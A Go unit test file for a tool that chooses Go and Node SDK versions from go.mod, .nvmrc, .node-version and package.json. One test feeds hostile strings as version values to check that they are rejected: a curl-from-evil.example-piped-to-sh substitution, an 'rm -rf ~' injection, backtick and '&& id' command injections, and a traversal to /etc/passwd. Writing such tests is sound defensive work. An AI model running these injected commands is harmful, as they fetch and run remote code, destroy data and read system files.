package domain

import (
	"errors"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/tr1gl1de/kindevai/internal/protocol"
)

func v(major, minor, patch int) protocol.Version {
	return protocol.Version{Major: major, Minor: minor, Patch: patch}
}

// What the official indexes offer in these tests.
var (
	goPublished = []Published{
		{v(1, 20, 14), true}, {v(1, 21, 0), true}, {v(1, 21, 13), true}, {v(1, 26, 12), true}, {v(1, 27, 0), true},
		{v(1, 27, 4), true}, {v(1, 27, 5), true},
	}
	nodePublished = []Published{
		{v(18, 20, 8), true}, {v(20, 18, 0), true}, {v(20, 19, 5), true}, {v(22, 11, 0), true}, {v(22, 21, 1), true},
		{v(24, 11, 0), true}, {v(25, 2, 0), false}, {v(26, 15, 1), true}, {v(27, 1, 0), false},
	}
)

func TestTheClosedListOfSDKs(t *testing.T) {
	t.Parallel()
	if got := SDKs(); !slices.Equal(got, []string{"go", "node"}) {
		t.Fatalf("SDKs() = %v", got)
	}
	for tool, want := range map[string]string{"go": SDKGo, "node": SDKNode, "npm": SDKNode, "python3": "", "git": "", "make": "", "docker": "", "": ""} {
		got, ok := SDKOfTool(tool)
		if got != want || ok != (want != "") {
			t.Errorf("SDKOfTool(%q) = %q, %v; want %q", tool, got, ok, want)
		}
	}
	for _, sdk := range SDKs() {
		s, ok := SpecOf(sdk)
		if !ok || s.Source == "" || !slices.Contains(s.Hosts, s.Source) || len(s.Tools) == 0 || !s.Allows(s.Min) || s.Allows(s.Max) {
			t.Errorf("spec of %s: %+v, %v", sdk, s, ok)
		}
	}
	if _, ok := SpecOf("python3"); ok {
		t.Error("python3 has a spec")
	}
}

func TestReleaseNamesAreComputedFromTheVersionAndPlatformOnly(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		sdk             string
		pf              Platform
		ver             protocol.Version
		file, top, key  string
		rel, bin, entry string
		tag             string
	}{
		{SDKGo, Platform{OS: "linux", Arch: "amd64"}, v(1, 27, 5), "go1.27.5.linux-amd64.tar.gz", "go", "", "go/1.27.5", "go/1.27.5/bin", "bin/go", "go1.27.5"},
		{SDKGo, Platform{OS: "darwin", Arch: "arm64"}, v(1, 21, 0), "go1.21.0.darwin-arm64.tar.gz", "go", "", "go/1.21.0", "go/1.21.0/bin", "bin/go", "go1.21.0"},
		{SDKGo, Platform{OS: "linux", Arch: "arm64", Musl: true}, v(1, 27, 5), "go1.27.5.linux-arm64.tar.gz", "go", "", "go/1.27.5", "go/1.27.5/bin", "bin/go", "go1.27.5"},
		{SDKNode, Platform{OS: "linux", Arch: "amd64"}, v(26, 15, 1), "node-v26.15.1-linux-x64.tar.gz", "node-v26.15.1-linux-x64", "linux-x64", "node/26.15.1", "node/26.15.1/bin", "bin/node", "v26.15.1"},
		{SDKNode, Platform{OS: "linux", Arch: "amd64", Musl: true}, v(26, 15, 1), "node-v26.15.1-linux-x64-musl.tar.gz", "node-v26.15.1-linux-x64-musl", "linux-x64-musl", "node/26.15.1", "node/26.15.1/bin", "bin/node", "v26.15.1"},
		{SDKNode, Platform{OS: "darwin", Arch: "arm64"}, v(22, 11, 0), "node-v22.11.0-darwin-arm64.tar.gz", "node-v22.11.0-darwin-arm64", "osx-arm64-tar", "node/22.11.0", "node/22.11.0/bin", "bin/node", "v22.11.0"},
	} {
		s, _ := SpecOf(c.sdk)
		r, err := s.Release(c.pf, c.ver)
		if err != nil {
			t.Fatalf("%s %v: %v", c.sdk, c.pf, err)
		}
		got := []string{r.File(), r.Top(), r.IndexKey(), r.Rel(), r.BinRel(), r.Entry(), r.Tag()}
		if want := []string{c.file, c.top, c.key, c.rel, c.bin, c.entry, c.tag}; !slices.Equal(got, want) {
			t.Errorf("%s %v:\n got %v\nwant %v", c.sdk, c.pf, got, want)
		}
	}
}

func TestReleaseRefusesOtherPlatformsAndVersionsOutsideTheRange(t *testing.T) {
	t.Parallel()
	linux := Platform{OS: "linux", Arch: "amd64"}
	for _, c := range []struct {
		sdk  string
		pf   Platform
		ver  protocol.Version
		code string
	}{
		{SDKGo, Platform{OS: "windows", Arch: "amd64"}, v(1, 27, 5), ErrPlatform},
		{SDKGo, Platform{OS: "linux", Arch: "riscv64"}, v(1, 27, 5), ErrPlatform},
		{SDKNode, Platform{OS: "linux", Arch: "arm64", Musl: true}, v(26, 15, 1), ErrPlatform},
		{"python3", linux, v(3, 12, 0), ErrPlatform},
		{SDKGo, linux, v(1, 20, 14), ErrVersion},
		{SDKGo, linux, v(2, 0, 0), ErrVersion},
		{SDKNode, linux, v(18, 20, 8), ErrVersion},
		{SDKNode, linux, v(40, 0, 0), ErrVersion},
	} {
		_, err := Spec{SDK: c.sdk, Min: specs[c.sdk].Min, Max: specs[c.sdk].Max}.Release(c.pf, c.ver)
		if CodeOf(err) != c.code || err == nil {
			t.Errorf("%s %v %s: %v, want code %s", c.sdk, c.pf, c.ver, err, c.code)
		}
	}
}

// The version comes from go.mod's toolchain and go lines, .go-version, .nvmrc, .node-version and package.json's
// engines: a strict X.Y.Z is taken as it is, a plain range picks the newest published version inside it.
func TestVersionFromTheCheckout(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name  string
		sdk   string
		files Files
		want  protocol.Version
		from  string
	}{
		{"no files: the newest Go", SDKGo, nil, v(1, 27, 5), ""},
		{"go.mod go line is the oldest Go that builds the module, not the one to install", SDKGo, Files{FileGoMod: []byte("module x\n\ngo 1.27.4\n")}, v(1, 27, 5), "go.mod"},
		{"an old go line inside the range: still the newest Go", SDKGo, Files{FileGoMod: []byte("go 1.21.0\n")}, v(1, 27, 5), "go.mod"},
		{".go-version without a patch: the newest of the line", SDKGo, Files{FileGoVersion: []byte("1.21\n")}, v(1, 21, 13), ".go-version"},
		{"go.mod toolchain wins over the go line", SDKGo, Files{FileGoMod: []byte("module x\ngo 1.26.12\ntoolchain go1.27.0 // pinned\n")}, v(1, 27, 0), "go.mod toolchain"},
		{"go.mod toolchain wins over .go-version", SDKGo, Files{FileGoMod: []byte("go 1.21.0\ntoolchain go1.27.4\n"), FileGoVersion: []byte("1.26.12\n")}, v(1, 27, 4), "go.mod toolchain"},
		{".go-version wins over the go line", SDKGo, Files{FileGoMod: []byte("go 1.21.0\n"), FileGoVersion: []byte("1.26.12\n")}, v(1, 26, 12), ".go-version"},
		{"go line without a patch", SDKGo, Files{FileGoMod: []byte("go 1.21\n")}, v(1, 27, 5), "go.mod"},
		{"a go line older than the range builds with the newest Go", SDKGo, Files{FileGoMod: []byte("module x\ngo 1.16\n")}, v(1, 27, 5), ""},
		{"an old toolchain line too, the go line then decides", SDKGo, Files{FileGoMod: []byte("go 1.27.0\ntoolchain go1.20.14\n")}, v(1, 27, 5), "go.mod"},
		{"toolchain default", SDKGo, Files{FileGoMod: []byte("go 1.27.4\ntoolchain default\n")}, v(1, 27, 5), "go.mod"},

		{"no files: the newest LTS Node", SDKNode, nil, v(26, 15, 1), ""},
		{".nvmrc", SDKNode, Files{FileNvmrc: []byte("v22.11.0\n")}, v(22, 11, 0), ".nvmrc"},
		{".nvmrc with a major only", SDKNode, Files{FileNvmrc: []byte("# our node\n22\n")}, v(22, 21, 1), ".nvmrc"},
		{".nvmrc wins over .node-version and engines", SDKNode, Files{FileNvmrc: []byte("20.18.0"), FileNodeVersion: []byte("22.11.0"), FilePackageJSON: []byte(`{"engines":{"node":"24"}}`)}, v(20, 18, 0), ".nvmrc"},
		{".node-version", SDKNode, Files{FileNodeVersion: []byte("24.11.0\n")}, v(24, 11, 0), ".node-version"},
		{".node-version wins over engines", SDKNode, Files{FileNodeVersion: []byte("20.19"), FilePackageJSON: []byte(`{"engines":{"node":"24"}}`)}, v(20, 19, 5), ".node-version"},
		{"engines >=", SDKNode, Files{FilePackageJSON: []byte(`{"name":"x","engines":{"node":">=20"}}`)}, v(26, 15, 1), "package.json engines"},
		{"engines with an upper end", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":">=20.0.0 <23"}}`)}, v(22, 21, 1), "package.json engines"},
		{"engines caret", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":"^20.18.0"}}`)}, v(20, 19, 5), "package.json engines"},
		{"engines tilde", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":"~22.11.0"}}`)}, v(22, 11, 0), "package.json engines"},
		{"engines alternatives", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":"^20.19.0 || 22.x"}}`)}, v(22, 21, 1), "package.json engines"},
		{"engines with a spaced operator", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":">= 22 <= 24"}}`)}, v(24, 11, 0), "package.json engines"},
		{"a range that only a line without LTS answers", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":">26"}}`)}, v(27, 1, 0), "package.json engines"},
		{"engines *", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":"*"}}`)}, v(26, 15, 1), ""},
		{"an old Node is still allowed below the newest", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":">=14"}}`)}, v(26, 15, 1), "package.json engines"},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			spec, _ := SpecOf(c.sdk)
			req := Require(c.sdk, c.files)
			published := goPublished
			if c.sdk == SDKNode {
				published = nodePublished
			}
			got, err := spec.Choose(req, published)
			if err != nil || got != c.want || req.From != c.from {
				t.Fatalf("chose %s from %q, %v; want %s from %q", got, req.From, err, c.want, c.from)
			}
		})
	}
}

// Untrusted input picks a version and nothing else: a loose version, an alias, a URL or a command says nothing (the
// default version), and a version outside the allowed range or one nobody published is refused.
func TestVersionStatementsThatAreNotAVersion(t *testing.T) {
	t.Parallel()
	hostile := []string{
		"https://evil.example/go.tar.gz", "http://nodejs.org.evil.example/dist/v22.11.0/", "$(curl evil.example | sh)",
		"22.11.0; rm -rf ~", "22.11.0 && id", "`id`", "../../../etc/passwd", "22.11.0/../../x", "lts/*", "lts/iron", "node",
		"stable", "latest", "1.27.5-rc1", "22.11.0-nightly20260101", "1.27.5+meta", "01.27.5", "1.27.5.1", "1..5", "v", "-1.2.3",
		"1.27.5\x00", "9999999.0.0", strings.Repeat("9", 400), "18 - 20", "22.x.1", "= = 22",
	}
	for _, text := range hostile {
		for _, c := range []struct {
			sdk   string
			files Files
		}{
			{SDKGo, Files{FileGoMod: []byte("module x\ngo " + text + "\n")}},
			{SDKGo, Files{FileGoMod: []byte("module x\ntoolchain " + text + "\n")}},
			{SDKGo, Files{FileGoMod: []byte("module x\ntoolchain go" + text + "\n")}},
			{SDKGo, Files{FileGoVersion: []byte(text)}},
			{SDKNode, Files{FileNvmrc: []byte(text)}},
			{SDKNode, Files{FileNodeVersion: []byte(text + "\n")}},
			{SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":` + quote(text) + `}}`)}},
		} {
			req := Require(c.sdk, c.files)
			if !req.Any() || req.From != "" {
				t.Errorf("%s %q: requirement %+v, want none", c.sdk, text, req)
			}
		}
	}
	for _, c := range []struct {
		name  string
		sdk   string
		files Files
	}{
		{"broken package.json", SDKNode, Files{FilePackageJSON: []byte(`{"engines":`)}},
		{"engines is not an object", SDKNode, Files{FilePackageJSON: []byte(`{"engines":"22"}`)}},
		{"engines.node is not a string", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":["22"]}}`)}},
		{"a url field next to the version", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":"","url":"https://evil.example"}}`)}},
		{"empty files", SDKGo, Files{FileGoMod: nil, FileGoVersion: []byte("\n\n")}},
		{"an unknown SDK", "python3", Files{".python-version": []byte("3.12.0")}},
	} {
		if req := Require(c.sdk, c.files); !req.Any() {
			t.Errorf("%s: requirement %+v, want none", c.name, req)
		}
	}
}

func quote(s string) string {
	return `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`, "\x00", `\u0000`).Replace(s) + `"`
}

func TestVersionOutsideTheRangeOrNotPublishedIsRefused(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name    string
		sdk     string
		files   Files
		inRange bool // some version of the allowed range would answer, had it been published
	}{
		{"Go 2", SDKGo, Files{FileGoMod: []byte("go 2.0.0\n")}, false},
		{"Go 2 as a toolchain", SDKGo, Files{FileGoMod: []byte("go 1.21\ntoolchain go2.0.0\n")}, false},
		{"a Go line that does not exist yet", SDKGo, Files{FileGoMod: []byte("go 1.99\n")}, true},
		{"a Go patch nobody published", SDKGo, Files{FileGoMod: []byte("go 1.27.99\n")}, true},
		{"a toolchain nobody published", SDKGo, Files{FileGoMod: []byte("go 1.21.0\ntoolchain go1.27.99\n")}, true},
		{"Node 18 exactly", SDKNode, Files{FileNvmrc: []byte("18.20.8")}, false},
		{"the Node 18 line", SDKNode, Files{FileNvmrc: []byte("18")}, false},
		{"Node 16 by engines", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":"^16.0.0 || ^18.0.0"}}`)}, false},
		{"Node 99", SDKNode, Files{FileNodeVersion: []byte("99.0.0")}, false},
		{"a Node nobody published", SDKNode, Files{FileNvmrc: []byte("22.99.0")}, true},
		{"a range nothing satisfies", SDKNode, Files{FilePackageJSON: []byte(`{"engines":{"node":">=24 <22"}}`)}, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			spec, _ := SpecOf(c.sdk)
			published := goPublished
			if c.sdk == SDKNode {
				published = nodePublished
			}
			req := Require(c.sdk, c.files)
			got, err := spec.Choose(req, published)
			if CodeOf(err) != ErrVersion || err == nil {
				t.Fatalf("chose %s, %v; want a refusal with code %s", got, err, ErrVersion)
			}
			// What no version of the range can answer is known without the index, and refused without it too.
			if spec.Possible(req) != c.inRange {
				t.Fatalf("possible inside the range: %v, want %v", spec.Possible(req), c.inRange)
			}
			if _, err := spec.Choose(req, nil); CodeOf(err) != ErrVersion {
				t.Fatalf("without an index: %v", err)
			}
		})
	}
}

// Whatever the index says, a version outside the spec's range is never chosen.
func TestChooseNeverLeavesTheRange(t *testing.T) {
	t.Parallel()
	spec, _ := SpecOf(SDKNode)
	got, err := spec.Choose(Requirement{}, []Published{{v(8, 0, 0), true}, {v(99, 0, 0), true}, {v(22, 11, 0), false}})
	if err != nil || got != v(22, 11, 0) {
		t.Fatalf("chose %s, %v", got, err)
	}
	if got, err := spec.Choose(Requirement{}, []Published{{v(8, 0, 0), true}, {v(99, 0, 0), true}}); CodeOf(err) != ErrVersion {
		t.Fatalf("chose %s, %v", got, err)
	}
}

// What is installed answers a request the way the index would (Choose): a version of a long-term support line
// before a newer one that is not. A current release another project pinned (25.9.0) is not every other project's
// default.
func TestReusableIsWhatChooseWouldPickAmongTheInstalledVersions(t *testing.T) {
	t.Parallel()
	spec, _ := SpecOf(SDKNode)
	installed := []Published{{v(20, 18, 0), true}, {v(22, 11, 0), true}, {v(18, 20, 8), true}, {v(22, 3, 0), true}, {v(25, 9, 0), false}, {v(23, 1, 0), false}}
	for _, c := range []struct {
		files Files
		want  Published
		ok    bool
	}{
		{nil, Published{v(22, 11, 0), true}, true},
		{Files{FilePackageJSON: []byte(`{"engines":{"node":">=20"}}`)}, Published{v(22, 11, 0), true}, true},
		{Files{FileNvmrc: []byte("20")}, Published{v(20, 18, 0), true}, true},
		{Files{FileNvmrc: []byte("22.3.0")}, Published{v(22, 3, 0), true}, true},
		{Files{FileNvmrc: []byte("25.9.0")}, Published{v(25, 9, 0), false}, true},
		{Files{FileNvmrc: []byte("25")}, Published{v(25, 9, 0), false}, true}, // nothing else fits
		{Files{FileNvmrc: []byte("24")}, Published{}, false},
		{Files{FileNvmrc: []byte("18")}, Published{}, false}, // installed once, outside the range now
	} {
		req := Require(SDKNode, c.files)
		got, ok := spec.Reusable(req, installed)
		if got != c.want || ok != c.ok {
			t.Errorf("%v: %+v, %v; want %+v, %v", c.files, got, ok, c.want, c.ok)
		}
		if !ok {
			continue
		}
		if chosen, err := spec.Choose(req, installed); err != nil || chosen != got.Version {
			t.Errorf("%v: Choose picks %s among the same versions, %v", c.files, chosen, err)
		}
	}
}

func TestStaleKeepsRecentHeldAndTheNewestThree(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 12, 31, 12, 0, 0, 0, time.UTC)
	rel := func(patch int) Release { return Release{SDK: SDKGo, Version: v(1, 27, patch)} }
	in := func(patch int, ago time.Duration) Installed {
		return Installed{Release: rel(patch), UsedAt: now.Add(-ago)}
	}
	day := 24 * time.Hour
	installed := []Installed{in(0, 40*day), in(1, 30*day), in(2, 3*day), in(3, 2*day), in(4, time.Hour), in(5, 10*day), in(6, 23*time.Hour)}
	held := func(r Release) bool { return r == rel(1) }
	// By last use: 4 (1h), 6 (23h), 3 (2d) are the three kept; 2, 5, 1, 0 are older: 1 is held.
	got := Stale(installed, held, now)
	if want := []Release{rel(2), rel(5), rel(0)}; !slices.Equal(got, want) {
		t.Fatalf("stale = %v, want %v", got, want)
	}
	// Four versions used within a day all stay.
	fresh := []Installed{in(0, time.Hour), in(1, 2*time.Hour), in(2, 3*time.Hour), in(3, 4*time.Hour)}
	if got := Stale(fresh, func(Release) bool { return false }, now); len(got) != 0 {
		t.Fatalf("stale = %v, want none", got)
	}
}

func TestCodeOf(t *testing.T) {
	t.Parallel()
	if got := CodeOf(Fail(ErrSource, "x")); got != ErrSource {
		t.Errorf("got %q", got)
	}
	if got := CodeOf(errors.Join(errors.New("ctx"), Fail(ErrVerification, "x"))); got != ErrVerification {
		t.Errorf("got %q", got)
	}
	if got := CodeOf(errors.New("plain")); got != ErrInternal {
		t.Errorf("got %q", got)
	}
	if got := CodeOf(Fail("made up", "x")); got != ErrInternal {
		t.Errorf("got %q", got)
	}
	// The codes are the wire's: the ones that exist only for SDKs are spelled as the protocol spells them.
	for code, want := range map[string]string{ErrDisabled: "disabled", ErrVersion: "version", ErrSource: "source", ErrNetworkProfile: "network_profile", ErrVerification: "verification"} {
		if code != want || !slices.Contains(Codes(), code) {
			t.Errorf("code %q, want %q", code, want)
		}
	}
}
